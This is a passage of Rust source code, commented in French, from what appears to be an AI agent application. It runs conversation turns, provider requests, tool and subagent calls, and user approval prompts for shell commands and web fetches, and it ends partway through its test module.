                _ = tokio::time::sleep(std::time::Duration::from_millis(50)) => {}
                // Arrêt du workflow (REQ-198) : le tour s'arrête comme par son bouton « Arrêter ».
                _ = arret.wait_for(|a| *a) => {
                    self.arreter(&id);
                    return Err("arrêt demandé".into());
                }
            }
        }
        let c = self.charger(&id).ok_or("conversation illisible")?;
        match c.entrees.last() {
            Some(Entree::Message {
                variante, texte, ..
            }) if variante == "erreur" => Err(texte.clone()),
            _ => Ok(c
                .entrees
                .iter()
                .rev()
                .find_map(|e| match e {
                    Entree::Agent { texte, .. } => Some(texte.clone()),
                    _ => None,
                })
                .unwrap_or_default()),
        }
    }

    /// Vrai si une conversation où figure l'agent `dossier` a un tour en cours (REQ-164).
    pub fn agent_occupe(&self, dossier: &str) -> bool {
        verrou(&self.registre).values().any(|t| {
            let c = verrou(&t.conv);
            c.en_cours && c.agents.iter().any(|a| a.dossier == dossier)
        })
    }

    /// Enregistre une conversation avec l'agent seul, le message, puis le refus en message
    /// d'erreur, sans tour ni requête (REQ-164).
    pub fn enregistrer_refus(&self, agent: &Agent, texte: &str, refus: &str) -> Result<(), String> {
        let maj = maintenant();
        let c = Conversation {
            id: nouvel_id()?,
            titre: titre(texte),
            profil: String::new(),
            cree: maj,
            maj,
            en_cours: false,
            instructions: String::new(),
            tokens: 0,
            entrees: vec![
                Entree::Utilisateur {
                    texte: texte.to_string(),
                },
                message_erreur(refus.to_string(), String::new()),
            ],
            agents: vec![AgentConv {
                dossier: agent.dossier.clone(),
                nom: agent.nom.clone(),
                avatar: agent.avatar.clone(),
                couleur: agent.couleur.clone(),
                profil: agent.profil.clone(),
                instructions: self.instructions_agent(agent, &[]),
                tokens: 0,
            }],
            actif: None,
            declenchee: true,
            restants: Vec::new(),
            etape: None,
            demande: None,
        };
        self.sauver(&c)
    }

    /// Le contexte des outils de l'instance, pour ses conversations et son serveur MCP.
    pub fn contexte(&self) -> Contexte {
        Contexte {
            projet: self.projet.clone(),
            client: self.client.clone(),
            limites: self.limites.clone(),
            agents: self.agents.clone(),
            reglages: self.reglages.clone(),
            lsp: self.lsp.clone(),
        }
    }

    /// Arrêt de Yaide : arrête les serveurs MCP et ce qu'ils ont lancé.
    pub async fn arreter_mcp(&self) {
        self.mcp.arreter().await;
    }

    async fn tour(self: Arc<Self>, conv: Arc<Mutex<Conversation>>) {
        // Une fois par message de l'utilisateur : les problèmes des serveurs MCP, puis les outils.
        let (defs, problemes) = self.mcp.preparer(&self.limites).await;
        let mut outils_tour = outils::integres(&self.projet);
        let offerts = outils_tour.iter().any(|d| d.nom == "knowledge_search");
        outils_tour.extend(defs);
        // REQ-108 : les collections nommées par « # » dans les messages de l'utilisateur.
        let nommees = if offerts {
            let g = verrou(&conv);
            let textes = g.entrees.iter().filter_map(|e| match e {
                Entree::Utilisateur { texte } => Some(texte.as_str()),
                _ => None,
            });
            outils::collections_nommees(&self.projet, textes)
        } else {
            Vec::new()
        };
        let note = if nommees.is_empty() {
            String::new()
        } else {
            format!(
                "The user named these knowledge base collections in this conversation: {}. Search them with knowledge_search (collections argument) when they may help.",
                nommees.join(", ")
            )
        };
        if !self.modifier(&conv, |c| {
            for p in problemes {
                c.entrees.push(Entree::Message {
                    variante: "alerte".into(),
                    texte: p.message,
                    detail: p.detail.unwrap_or_default(),
                });
            }
        }) {
            return;
        }
        let dossiers: Vec<String> = verrou(&conv)
            .agents
            .iter()
            .map(|a| a.dossier.clone())
            .collect();
        if dossiers.is_empty() {
            self.boucle(&conv, None, &outils_tour, &note).await;
        } else {
            for d in dossiers {
                if !self.modifier(&conv, |c| c.actif = Some(d.clone())) {
                    break;
                }
                if !self.boucle(&conv, Some(d), &outils_tour, &note).await {
                    break;
                }
            }
        }
        // Le verrou des déclencheurs : une vérification voit le tour en cours, ou fini et
        // l'état des agents déjà pris (REQ-164).
        let mut etat = verrou(&self.declencheurs);
        let (id, dossiers) = {
            let mut c = verrou(&conv);
            let erreur = matches!(
                c.entrees.last(),
                Some(Entree::Message { variante, .. }) if variante == "erreur"
            );
            self.finir_declenche(&c.id, if erreur { "erreur" } else { "fin" });
            if c.en_cours {
                c.en_cours = false;
                c.actif = None;
                c.etape = None;
                c.maj = maintenant();
                self.sauver_ou_dire(&c);
            }
            (c.id.clone(), c.agents.clone())
        };
        verrou(&self.registre).remove(&id);
        self.reprendre_etat(&mut etat, &dossiers);
    }

    /// Les déclencheurs des agents repartent de l'état du moment (fin d'un tour).
    fn reprendre_etat(&self, etat: &mut declencheurs::Etat, agents: &[AgentConv]) {
        for a in agents {
            if let Some(agent) = self.agents.lire(&a.dossier) {
                declencheurs::rafraichir(etat, &self.projet, &agent);
            }
        }
    }

    pub fn reglages(&self) -> &Arc<Reglages> {
        &self.reglages
    }

    /// Les déclencheurs d'un agent : à n'utiliser que par `declencheurs::passer`.
    pub fn etat_declencheurs(&self) -> &Mutex<declencheurs::Etat> {
        &self.declencheurs
    }

    /// Requête au provider d'un profil. `None` si le provider du profil est inconnu.
    async fn requete(
        &self,
        p: &Profil,
        instructions: &str,
        historique: &[Message],
        definitions: &[provider::DefOutil],
        conv: Option<&Mutex<Conversation>>,
        (auteur, sous_agent): (Option<String>, Option<(&str, usize)>),
    ) -> Option<(&'static str, Result<provider::Reponse, ErreurProvider>)> {
        let prov = reglages::provider(&p.provider)?;
        if let Some(conv) = conv {
            let mut c = verrou(conv);
            if c.en_cours {
                let rang = match sous_agent {
                    None => c.entrees.len(),
                    Some((id, _)) => c
                        .entrees
                        .iter()
                        .rposition(|e| matches!(e, Entree::Outil { id: i, .. } if i == id))
                        .unwrap_or(c.entrees.len()),
                };
                c.etape = Some(Etape {
                    phase: "attend",
                    provider: prov.nom(),
                    auteur,
                    raisonnement: String::new(),
                    rang,
                    sous_agent: sous_agent.map(|(id, r)| (id.to_string(), r)),
                });
            }
        }
        let reglage = Reglage {
            modele: p.modele.clone(),
            effort: p.effort.as_deref().and_then(|e| match e {
                "faible" => Some(Effort::Faible),
                "moyen" => Some(Effort::Moyen),
                "eleve" => Some(Effort::Eleve),
                _ => None,
            }),
            sortie_max: p.sortie_max.map(|n| n.min(u32::MAX as u64) as u32),
            temperature: p.temperature.map(|t| t as f32),
        };
        let adresse = self
            .reglages
            .adresse(prov.id())
            .unwrap_or_else(|| prov.adresse_par_defaut().to_string());
        let cle = self.reglages.cle(prov.id());
        let res = provider::envoyer(
            &self.client,
            prov,
            &adresse,
            cle.as_deref(),
            &reglage,
            instructions,
            historique,
            definitions,
            &mut |progres| {
                let Some(conv) = conv else { return };
                if let Some(e) = verrou(conv).etape.as_mut() {
                    match progres {
                        provider::Progres::Raisonne(t) if e.phase != "repond" => {
                            e.phase = "raisonne";
                            e.raisonnement = t;
                        }
                        provider::Progres::Raisonne(_) => {}
                        provider::Progres::Repond => e.phase = "repond",
                    }
                }
            },
        )
        .await;
        Some((prov.nom(), res))
    }

    /// Exécute un appel d'outil : serveur MCP pour `mcp__…`, sinon outil intégré.
    /// `conv` : la conversation (absente pour le serveur MCP) ; `journal` : celui du sous-agent.
    async fn executer_appel(
        &self,
        ctx: &Contexte,
        appel: &Appel,
        conv: Option<&Mutex<Conversation>>,
        journal: &[Entree],
        sous_agent: bool,
    ) -> outils::Resultat {
        if self.question_requise(appel, conv, journal) {
            let Some(conv) = conv else {
                return outils::Resultat {
                    contenu: "Not run: this call needs the user's approval, and this subagent has no conversation to ask in.".into(),
                    echec: true,
                };
            };
            if !self.demander(conv, appel, sous_agent).await {
                return outils::Resultat {
                    contenu: "Refused by the user. Do not retry this command without asking."
                        .into(),
                    echec: true,
                };
            }
        }
        if appel.nom.starts_with("mcp__") {
            self.mcp
                .appeler(&appel.nom, &appel.arguments, &self.limites)
                .await
        } else if appel.nom == "run_workflow" {
            self.lancer_workflow(&appel.arguments)
        } else {
            outils::executer(&appel.nom, &appel.arguments, ctx).await
        }
    }

    /// `bash` (avec une commande en texte), `save_mcp_server`, `save_provider` (la clé d'API
    /// part à l'adresse du provider) et `webfetch` vers un hôte inconnu posent la question selon
    /// le réglage, relu à chaque appel (REQ-291).
    fn question_requise(
        &self,
        appel: &Appel,
        conv: Option<&Mutex<Conversation>>,
        journal: &[Entree],
    ) -> bool {
        let concerne = match appel.nom.as_str() {
            "bash" => appel.arguments["command"].is_string(),
            "save_mcp_server" | "save_provider" => true,
            "webfetch" => appel.arguments["url"]
                .as_str()
                .and_then(web::hote)
                .is_some_and(|h| !hote_connu(&h, conv, journal)),
            _ => false,
        };
        concerne
            && match self.reglages.demander_avant_commande() {
                "jamais" => false,
                "apresWeb" => {
                    a_lu_le_web(journal) || conv.is_some_and(|c| a_lu_le_web(&verrou(c).entrees))
                }
                _ => true,
            }
    }

    /// Pose la question et attend la réponse, sans verrou et sans limite de temps.
    /// Faux : refus, tour fini ou canal fermé.
    async fn demander(&self, conv: &Mutex<Conversation>, appel: &Appel, sous_agent: bool) -> bool {
        let Ok(id) = nouvel_id() else { return false };
        let texte = match appel.nom.as_str() {
            "bash" => appel.arguments["command"].as_str(),
            "webfetch" => appel.arguments["url"].as_str(),
            _ => None,
        };
        let commande = match texte {
            Some(t) => t.to_string(),
            None => serde_json::to_string_pretty(&appel.arguments).unwrap_or_default(),
        };
        let site = texte
            .filter(|_| appel.nom == "webfetch")
            .and_then(web::hote);
        let (tx, rx) = tokio::sync::oneshot::channel();
        let id_conv;
        {
            let mut c = verrou(conv);
            if !c.en_cours {
                return false;
            }
            id_conv = c.id.clone();
            let agent = c
                .actif
                .as_ref()
                .and_then(|d| c.agents.iter().find(|a| a.dossier == *d))
                .map(|a| a.nom.clone());
            c.demande = Some(Demande {
                id,
                appel: appel.id.clone(),
                agent,
                sous_agent,
                outil: appel.nom.clone(),
                commande,
                site,
                reponse: Arc::new(Mutex::new(Some(tx))),
            });
        }
        // Tour déclenché : la ligne « Avertissement » du toast, une seule fois par demande.
        let declenche = verrou(&self.declenches).get(&id_conv).cloned();
        if let Some((agent, evenement)) = declenche {
            self.logs.ecrire(
                Severite::Avertissement,
                &format!(
                    "{agent} attend votre accord pour {} : {evenement}. Ouvrez sa conversation par « Conversations ».",
                    appel.nom
                ),
            );
        }
        rx.await.unwrap_or(false)
    }

    /// Outil `subagent` (REQ-100) : une boucle en mémoire, sans journal ni compteur.
    async fn sous_agent(
        &self,
        p: &Profil,
        arguments: &Value,
        definitions: &[provider::DefOutil],
        conv: Option<&Mutex<Conversation>>,
        id_appel: &str,
    ) -> outils::Resultat {
        let Some(consigne) = arguments["prompt"].as_str() else {
            return outils::Resultat {
                contenu: "Missing or invalid argument: prompt.".into(),
                echec: true,
            };
        };
        let arret = |m: String| outils::Resultat {
            contenu: format!("The subagent stopped: {m}"),
            echec: true,
        };
        let ctx = self.contexte();
        let instructions = self.instructions();
        let definitions: Vec<provider::DefOutil> = definitions
            .iter()
            .filter(|d| d.nom != "subagent")
            .cloned()
            .collect();
        let mut journal = vec![Entree::Utilisateur {
            texte: consigne.to_string(),
        }];
        let auteur = conv.and_then(|c| verrou(c).actif.clone());
        let arret_tour = || arret("the turn was stopped.".into());
        if !self.copier_etapes(conv, id_appel, &journal) {
            return arret_tour();
        }
        loop {
            let Some((nom, res)) = self
                .requete(
                    p,
                    &instructions,
                    &messages(&journal),
                    &definitions,
                    conv,
                    (auteur.clone(), Some((id_appel, journal.len()))),
                )
                .await
            else {
                return arret("its profile has no provider.".into());
            };
            let rep = match res {
                Ok(r) => r,
                Err(ErreurProvider::Refus { code, corps }) => {
                    self.logs.ecrire(
                        Severite::Erreur,
                        &format!("{nom} a refusé la requête ({code})."),
                    );
                    return arret(format!("{nom} refused the request ({code}). {corps}"));
                }
                Err(ErreurProvider::Interrompue { corps }) => {
                    return arret(format!("{nom} interrupted its response. {corps}"));
                }
                Err(ErreurProvider::Injoignable(cause)) => {
                    return arret(format!("{nom} is unreachable: {cause}."));
                }
            };
            if rep.appels.is_empty() {
                journal.push(Entree::Agent {
                    texte: rep.texte.clone(),
                    raisonnement: rep.raisonnement,
                    blocs: rep.blocs,
                    auteur: None,
                });
                if !self.copier_etapes(conv, id_appel, &journal) {
                    return arret_tour();
                }
                return outils::Resultat {
                    contenu: rep.texte,
                    echec: false,
                };
            }
            if p.fenetre.is_some_and(|f| rep.tokens >= f) {
                return arret("its context window is full.".into());
            }
            let appels = rep.appels.clone();
            journal.push(Entree::Agent {
                texte: rep.texte,
                raisonnement: rep.raisonnement,
                blocs: rep.blocs,
                auteur: None,
            });
            if !self.copier_etapes(conv, id_appel, &journal) {
                return arret_tour();
            }
            for appel in appels {
                let (serveur, outil) = match self.mcp.identite(&appel.nom).await {
                    Some((s, o)) if appel.nom.starts_with("mcp__") => (Some(s), Some(o)),
                    _ => (None, None),
                };
                journal.push(Entree::Outil {
                    argument: outils::argument_principal(&appel.nom, &appel.arguments),
                    id: appel.id.clone(),
                    nom: appel.nom.clone(),
                    arguments: appel.arguments.clone(),
                    etat: "enCours".into(),
                    resultat: String::new(),
                    auteur: None,
                    serveur,
                    outil,
                    etapes: None,
                });
                if !self.copier_etapes(conv, id_appel, &journal) {
                    return arret_tour();
                }
                let r = self
                    .executer_appel(&ctx, &appel, conv, &journal, true)
                    .await;
                if let Some(Entree::Outil { etat, resultat, .. }) = journal.last_mut() {
                    *etat = if r.echec { "echec" } else { "reussi" }.into();
                    *resultat = r.contenu;
                }
                if !self.copier_etapes(conv, id_appel, &journal) {
                    return arret_tour();
                }
            }
        }
    }

    /// `subagent` appelé par le serveur MCP (REQ-189) : sans conversation, profil par défaut,
    /// outils du tour sans `subagent`, étapes gardées nulle part. Le refus de REQ-055 sans profil.
    pub async fn sous_agent_mcp(&self, arguments: &Value) -> outils::Resultat {
        let Some(p) = self.profil_agent(None) else {
            let refus = Refus {
                motif: "sans-profil",
                provider: None,
            };
            return outils::Resultat {
                contenu: declencheurs::phrase_de_refus(&refus),
                echec: true,
            };
        };
        let (defs, _) = self.mcp.preparer(&self.limites).await;
        let mut definitions = outils::integres(&self.projet);
        definitions.extend(defs);
        self.sous_agent(&p, arguments, &definitions, None, "").await
    }

    /// Recopie le journal du sous-agent dans les étapes de son appel. Faux si le tour est arrêté.
    fn copier_etapes(
        &self,
        conv: Option<&Mutex<Conversation>>,
        id_appel: &str,
        journal: &[Entree],
    ) -> bool {
        let Some(conv) = conv else { return true };
        self.modifier(conv, |c| {
            c.etape = None;
            let entree = c.entrees.iter_mut().rev().find(
                |e| matches!(e, Entree::Outil { id, etat, .. } if id == id_appel && etat == "enCours"),
            );
            if let Some(Entree::Outil { etapes, .. }) = entree {
                *etapes = Some(journal.to_vec());
            }
        })
    }

    /// Faux si le tour entier doit finir (erreur, arrêt).
    async fn boucle(
        &self,
        conv: &Mutex<Conversation>,
        agent: Option<String>,
        definitions: &[provider::DefOutil],
        note: &str,
    ) -> bool {
        let ctx = self.contexte();
        loop {
            let (profil_trouve, instructions, historique) = {
                let c = verrou(conv);
                match &agent {
                    None => (
                        self.profil(&c.profil),
                        c.instructions.clone(),
                        messages(&c.entrees),
                    ),
                    Some(d) => {
                        let noms: Vec<(String, String)> = c
                            .agents
                            .iter()
                            .map(|a| (a.dossier.clone(), a.nom.clone()))
                            .collect();
                        let a = c.agents.iter().find(|a| a.dossier == *d);
                        let skills: Vec<String> =
                            self.skills_de(d).into_iter().map(|(d, _, _)| d).collect();
                        (
                            a.and_then(|a| self.profil_agent(a.profil.as_deref())),
                            a.map(|a| a.instructions.clone()).unwrap_or_default(),
                            messages_pour(&c.entrees, Some(d), &noms, &skills),
                        )
                    }
                }
            };
            let instructions = if note.is_empty() {
                instructions
            } else if instructions.is_empty() {
                note.to_string()
            } else {
                format!("{instructions}\n\n{note}")
            };
            let Some(p) = profil_trouve else {
                self.modifier(conv, |c| {
                    c.entrees
                        .push(message_erreur("Profil introuvable.".into(), String::new()))
                });
                return false;
            };
            let Some((nom, res)) = self
                .requete(
                    &p,
                    &instructions,
                    &historique,
                    definitions,
                    Some(conv),
                    (agent.clone(), None),
                )
                .await
            else {
                self.modifier(conv, |c| {
                    c.entrees
                        .push(message_erreur("Profil introuvable.".into(), String::new()))
                });
                return false;
            };
            let rep = match res {
                Ok(r) => r,
                Err(e) => {
                    let entree = match e {
                        ErreurProvider::Refus { code, corps } => {
                            message_erreur(format!("{nom} a refusé la requête ({code})."), corps)
                        }
                        ErreurProvider::Interrompue { corps } => {
                            message_erreur(format!("{nom} a interrompu sa réponse."), corps)
                        }
                        ErreurProvider::Injoignable(cause) => message_erreur(
                            format!("{nom} est injoignable : {cause}."),
                            String::new(),
                        ),
                    };
                    // Le détail (corps de la réponse) reste dans la conversation, hors du journal.
                    if let Entree::Message { texte, .. } = &entree {
                        self.logs.ecrire(Severite::Erreur, texte);
                    }
                    self.modifier(conv, |c| {
                        c.etape = None;
                        c.entrees.push(entree)
                    });
                    return false;
                }
            };
            // Serveur et outil d'origine des appels MCP, pris une fois pour la boucle et `ranger`.
            let mut appels: Vec<(Appel, Option<String>, Option<String>)> = Vec::new();
            for a in &rep.appels {
                let (serveur, outil) = match self.mcp.identite(&a.nom).await {
                    Some((s, o)) if a.nom.starts_with("mcp__") => (Some(s), Some(o)),
                    _ => (None, None),
                };
                appels.push((a.clone(), serveur, outil));
            }
            let restants = appels.clone();
            let continuer = self.modifier(conv, |c| {
                c.etape = None;
                c.tokens = rep.tokens;
                if let Some(a) = c
                    .agents
                    .iter_mut()
                    .find(|a| Some(&a.dossier) == agent.as_ref())
                {
                    a.tokens = rep.tokens;
                }
                if !rep.texte.is_empty()
                    || !rep.appels.is_empty()
                    || !rep.raisonnement.is_empty()
                    || !rep.blocs.is_empty()
                {
                    c.entrees.push(Entree::Agent {
                        texte: rep.texte,
                        raisonnement: rep.raisonnement,
                        blocs: rep.blocs,
                        auteur: agent.clone(),
                    });
                }
                c.restants = restants;
            });
            if !continuer {
                return false;
            }
            if appels.is_empty() {
                return true;
            }
            for (appel, serveur, outil) in appels {
                let argument = outils::argument_principal(&appel.nom, &appel.arguments);
                let commence = self.modifier(conv, |c| {
                    if !c.restants.is_empty() {
                        c.restants.remove(0);
                    }
                    c.entrees.push(Entree::Outil {
                        id: appel.id.clone(),
                        nom: appel.nom.clone(),
                        arguments: appel.arguments.clone(),
                        argument,
                        etat: "enCours".into(),
                        resultat: String::new(),
                        auteur: agent.clone(),
                        etapes: (appel.nom == "subagent").then(Vec::new),
                        serveur,
                        outil,
                    });
                });
                if !commence {
                    return false;
                }
                let r = if appel.nom == "subagent" {
                    self.sous_agent(&p, &appel.arguments, definitions, Some(conv), &appel.id)
                        .await
                } else {
                    self.executer_appel(&ctx, &appel, Some(conv), &[], false)
                        .await
                };
                let fini = self.modifier(conv, |c| {
                    c.etape = None;
                    let entree = c.entrees.iter_mut().rev().find(
                        |e| matches!(e, Entree::Outil { id, etat, .. } if *id == appel.id && etat == "enCours"),
                    );
                    if let Some(Entree::Outil {
                        etat, resultat, ..
                    }) = entree
                    {
                        *etat = if r.echec { "echec" } else { "reussi" }.into();
                        *resultat = r.contenu;
                    }
                });
                if !fini {
                    return false;
                }
            }
        }
    }

    /// Arrête le tour en cours. Faux si la conversation n'existe pas.
    pub fn arreter(&self, id: &str) -> bool {
        let mut etat = verrou(&self.declencheurs);
        let tour = verrou(&self.registre).remove(id);
        match tour {
            Some(t) => {
                t.abort.abort();
                let mut c = verrou(&t.conv);
                self.finir_declenche(id, "erreur");
                if c.en_cours {
                    ranger(&mut c, false);
                    c.maj = maintenant();
                    self.sauver_ou_dire(&c);
                }
                let dossiers = c.agents.clone();
                drop(c);
                self.reprendre_etat(&mut etat, &dossiers);
                true
            }
            None => self.lire(id, 0).is_some(),
        }
    }

    /// La conversation à partir de l'entrée `depuis`. Une conversation marquée en cours
    /// et absente du registre vient d'un Yaide arrêté : elle est remise en ordre.
    pub fn lire(&self, id: &str, depuis: usize) -> Option<Value> {
        if !id_valide(id) {
            return None;
        }
        let registre = verrou(&self.registre);
        let c = match registre.get(id) {
            Some(t) => verrou(&t.conv).clone(),
            None => {
                let mut c = self.charger(id)?;
                if c.en_cours {
                    ranger(&mut c, true);
                    self.sauver_ou_dire(&c);
                }
                c
            }
        };
        drop(registre);
        let total = c.entrees.len();
        let mut lu = json!({
            "titre": c.titre, "profil": c.profil, "enCours": c.en_cours,
            "tokens": c.tokens, "total": total, "actif": c.actif,
            "agents": c.agents.iter().map(|a| json!({
                "dossier": a.dossier, "nom": a.nom, "avatar": a.avatar,
                "couleur": a.couleur, "profil": a.profil, "tokens": a.tokens,
            })).collect::<Vec<_>>(),
            "entrees": c.entrees[depuis.min(total)..],
        });
        if let Some(e) = &c.etape {
            let mut etape = json!({
                "phase": e.phase, "provider": e.provider, "auteur": e.auteur,
                "raisonnement": e.raisonnement, "rang": e.rang,
            });
            if let Some((id, rang)) = &e.sous_agent {
                etape["sousAgent"] = json!(id);
                etape["rangEtape"] = json!(rang);
            }
            lu["etape"] = etape;
        }
        if let Some(d) = &c.demande {
            lu["demande"] = json!({
                "id": d.id, "appel": d.appel, "agent": d.agent, "sousAgent": d.sous_agent,
                "outil": d.outil, "commande": d.commande,
            });
            if let Some(site) = &d.site {
                lu["demande"]["site"] = json!(site);
            }
        }
        Some(lu)
    }

    /// Réponse à la demande `demande` de la conversation `id` (REQ-291). Faux si la conversation
    /// n'a pas de tour en cours ou si cette demande est inconnue ou déjà traitée.
    pub fn repondre_autorisation(&self, id: &str, demande: &str, autoriser: bool) -> bool {
        let registre = verrou(&self.registre);
        let Some(t) = registre.get(id) else {
            return false;
        };
        let mut c = verrou(&t.conv);
        if c.demande.as_ref().is_none_or(|d| d.id != demande) {
            return false;
        }
        let d = c.demande.take();
        let envoi = d.and_then(|d| verrou(&d.reponse).take());
        envoi.is_some_and(|tx| tx.send(autoriser).is_ok())
    }

    /// `[{ id, titre, maj }]`, le plus récent en premier.
    pub fn liste(&self) -> Value {
        let mut toutes: Vec<Conversation> = std::fs::read_dir(&self.dossier)
            .into_iter()
            .flatten()
            .flatten()
            // Les fichiers temporaires de l'écriture atomique ne sont pas des conversations.
            .filter(|e| e.path().extension().is_some_and(|x| x == "json"))
            .filter_map(|e| serde_json::from_slice(&std::fs::read(e.path()).ok()?).ok())
            .collect();
        toutes.sort_by_key(|a| std::cmp::Reverse(a.maj));
        toutes
            .iter()
            .map(|c| json!({ "id": c.id, "titre": c.titre, "maj": c.maj }))
            .collect()
    }
}

#[cfg(test)]
mod tests {
    #![allow(non_snake_case)]
    use super::*;
    use axum::{body::Bytes, extract::State, http::StatusCode, Router};
    use std::collections::VecDeque;
    use std::path::Path;
    use std::time::Duration;

    type Script = Arc<Mutex<VecDeque<(u16, Value, u64)>>>;
    type Recues = Arc<Mutex<Vec<Value>>>;

    #[derive(Clone)]
    struct Faux {
        script: Script,
        recues: Recues,
    }

    async fn repondre(State(f): State<Faux>, corps: Bytes) -> (StatusCode, String) {
        f.recues
            .lock()
            .unwrap()
            .push(serde_json::from_slice(&corps).unwrap_or(Value::Null));
        let suivante = f.script.lock().unwrap().pop_front();
        match suivante {
            Some((code, v, delai)) => {
                tokio::time::sleep(Duration::from_millis(delai)).await;
                (StatusCode::from_u16(code).unwrap(), v.to_string())
            }
            None => (StatusCode::INTERNAL_SERVER_ERROR, "plus de réponse".into()),
        }
    }

    struct Banc {
        dir: PathBuf,
        g: Arc<Gestionnaire>,
        reglages: Arc<Reglages>,
        script: Script,
        recues: Recues,
        profil: String,
    }

    fn texte(t: &str, tokens: u64) -> (u16, Value, u64) {
        (
            200,
            json!({"choices": [{"message": {"content": t}}],
                   "usage": {"prompt_tokens": tokens, "completion_tokens": 0}}),
            0,
        )
    }

    fn appels(liste: &[(&str, &str, Value)]) -> (u16, Value, u64) {
        let tc: Vec<Value> = liste
            .iter()
            .map(|(id, nom, a)| {
                json!({"id": id, "type": "function",
                       "function": {"name": nom, "arguments": a.to_string()}})
            })
            .collect();
        (
            200,
            json!({"choices": [{"message": {"content": null, "tool_calls": tc}}],
                   "usage": {"prompt_tokens": 5, "completion_tokens": 1}}),
            0,
        )
    }

    fn gestionnaire(dir: &Path, reglages: &Arc<Reglages>) -> Arc<Gestionnaire> {
        let _ = rustls::crypto::ring::default_provider().install_default();
        let agents = Arc::new(Agents::new(dir.join(".yaide"), reglages.clone()));
        Arc::new(Gestionnaire::new(
            dir.to_path_buf(),
            reglages.clone(),
            agents,
            Limites::default(),
        ))
    }

    /// Banc dont le réglage « Demander avant une commande » est « Jamais » (REQ-291).
    async fn banc(nom: &str, cle: bool, fenetre: Option<u64>) -> Banc {
        let b = banc_sans_regle(nom, cle, fenetre).await;
        b.reglages.enregistrer_regle("jamais").unwrap();
        b
    }

    async fn banc_sans_regle(nom: &str, cle: bool, fenetre: Option<u64>) -> Banc {
        let dir = std::env::temp_dir().join(format!("conv-{nom}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let dir = dir.canonicalize().unwrap();
        let script: Script = Default::default();
        let recues: Recues = Default::default();
        let app = Router::new().fallback(repondre).with_state(Faux {
            script: script.clone(),
            recues: recues.clone(),
        });
        let ecoute = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let adresse = format!("http://{}", ecoute.local_addr().unwrap());
        tokio::spawn(async move { axum::serve(ecoute, app).await.unwrap() });
        let reglages = Arc::new(Reglages::new(dir.join("config"), dir.join("cfg")));
        let mut corps = json!({"adresse": adresse});
        if cle {
            corps["cle"] = json!("sk-test");
        }
        reglages.enregistrer_provider("openai", &corps).unwrap();
        let mut p = json!({"nom": "p", "provider": "openai", "modele": "m"});
        if let Some(f) = fenetre {
            p["fenetre"] = json!(f);
        }
        reglages.enregistrer_profil(&p).unwrap();
        let profil = reglages.vue()["profils"][0]["id"]
            .as_str()
            .unwrap()
            .to_string();
        let g = gestionnaire(&dir, &reglages);
        Banc {
            dir,
            g,
            reglages,
            script,
            recues,
            profil,
        }
    }

    impl Banc {
        fn scenario(&self, reps: Vec<(u16, Value, u64)>) {
            self.script.lock().unwrap().extend(reps);
        }
        fn envoyer(&self, conv: Option<&str>, t: &str) -> Result<String, ErreurEnvoi> {
            self.g.envoyer(conv, &self.profil, t)
        }
        async fn attendre(&self, id: &str, ok: impl Fn(&Value) -> bool) -> Value {
            for _ in 0..250 {
                let v = self.g.lire(id, 0).unwrap();
                if ok(&v) {
                    return v;
                }
                tokio::time::sleep(Duration::from_millis(20)).await;
            }
            panic!("condition jamais atteinte : {:?}", self.g.lire(id, 0));
        }
        async fn fini(&self, id: &str) -> Value {
            self.attendre(id, |v| v["enCours"] == false).await
        }
        fn nb_requetes(&self) -> usize {
            self.recues.lock().unwrap().len()
        }
        fn requete(&self, i: usize) -> String {
            self.recues.lock().unwrap()[i].to_string()
        }
        fn fichier(&self, id: &str) -> PathBuf {
            self.dir
                .join(".yaide")
                .join("conversations")
                .join(format!("{id}.json"))
        }
    }

    #[tokio::test]
    async fn REQ055_AC1_read_puis_fini() {
        let b = banc("ac1", true, None).await;
        std::fs::write(b.dir.join("README.md"), "contenu-du-readme").unwrap();
        b.scenario(vec![
            appels(&[("c1", "read", json!({"path": "README.md"}))]),
            texte("fini", 10),
        ]);
        let id = b.envoyer(None, "lis le README").unwrap();
        let v = b.fini(&id).await;
        let e = v["entrees"].as_array().unwrap();
        assert_eq!(e.len(), 4, "{e:?}");
        assert_eq!(
            e[0],
            json!({"type": "utilisateur", "texte": "lis le README"})
        );
        assert_eq!(e[1]["type"], "agent");
        assert_eq!(e[2]["type"], "outil");
        assert_eq!(e[2]["nom"], "read");
        assert_eq!(e[2]["argument"], "README.md");
        assert_eq!(e[2]["etat"], "reussi");
        assert!(e[2]["resultat"]
            .as_str()
            .unwrap()
            .contains("contenu-du-readme"));
        assert_eq!(e[3], json!({"type": "agent", "texte": "fini"}));
        assert_eq!(v["tokens"], 10);
        assert_eq!(v["titre"], "lis le README");
        assert!(b.requete(1).contains("contenu-du-readme"));
        assert_eq!(b.nb_requetes(), 2);
        let disque: Value =
            serde_json::from_slice(&std::fs::read(b.fichier(&id)).unwrap()).unwrap();
        assert_eq!(disque["enCours"], false);
        assert_eq!(disque["entrees"].as_array().unwrap().len(), 4);
    }

    #[tokio::test]
    async fn REQ055_AC2_agents_md_dans_les_instructions_ou_absent() {
        let b = banc("ac2", true, None).await;
        std::fs::write(b.dir.join("AGENTS.md"), "regle-maison-42").unwrap();
        b.scenario(vec![texte("ok", 1)]);
        let id = b.envoyer(None, "salut").unwrap();
        b.fini(&id).await;
        assert!(b.requete(0).contains("regle-maison-42"));
        let disque: Value =
            serde_json::from_slice(&std::fs::read(b.fichier(&id)).unwrap()).unwrap();
        assert!(disque["instructions"]
            .as_str()
            .unwrap()
            .contains("regle-maison-42"));

        let c = banc("ac2b", true, None).await;
        c.scenario(vec![texte("ok", 1)]);
        let id = c.envoyer(None, "salut").unwrap();
        let v = c.fini(&id).await;
        assert_eq!(v["entrees"][1]["texte"], "ok");
        assert!(!c.requete(0).contains("AGENTS.md"));
    }

    fn verifier_consignes_lsp(instructions: &str) {
        for outil in [
            "grep",
            "lsp_diagnostics",
            "lsp_definition",
            "lsp_implementation",
            "lsp_references",
            "lsp_hover",
            "lsp_symbols",
            "lsp_rename",
            "lsp_code_actions",
            "lsp_format",
        ] {
            assert!(
                instructions.contains(outil),
                "{outil} absent de {instructions}"
            );
        }
        assert!(instructions.contains("To search text in the project, prefer grep to bash."));
        assert!(instructions.contains("To navigate and refactor code (diagnostics, definitions, implementations, references, hover, symbols, renaming, code actions, formatting), prefer the lsp_* tools to bash and to manual edits."));
    }

    #[tokio::test]
    async fn REQ239_AC1_consignes_grep_et_lsp_sans_agent_agent_personnalise_et_sous_agent() {
        let b = banc("a239-sans", true, None).await;
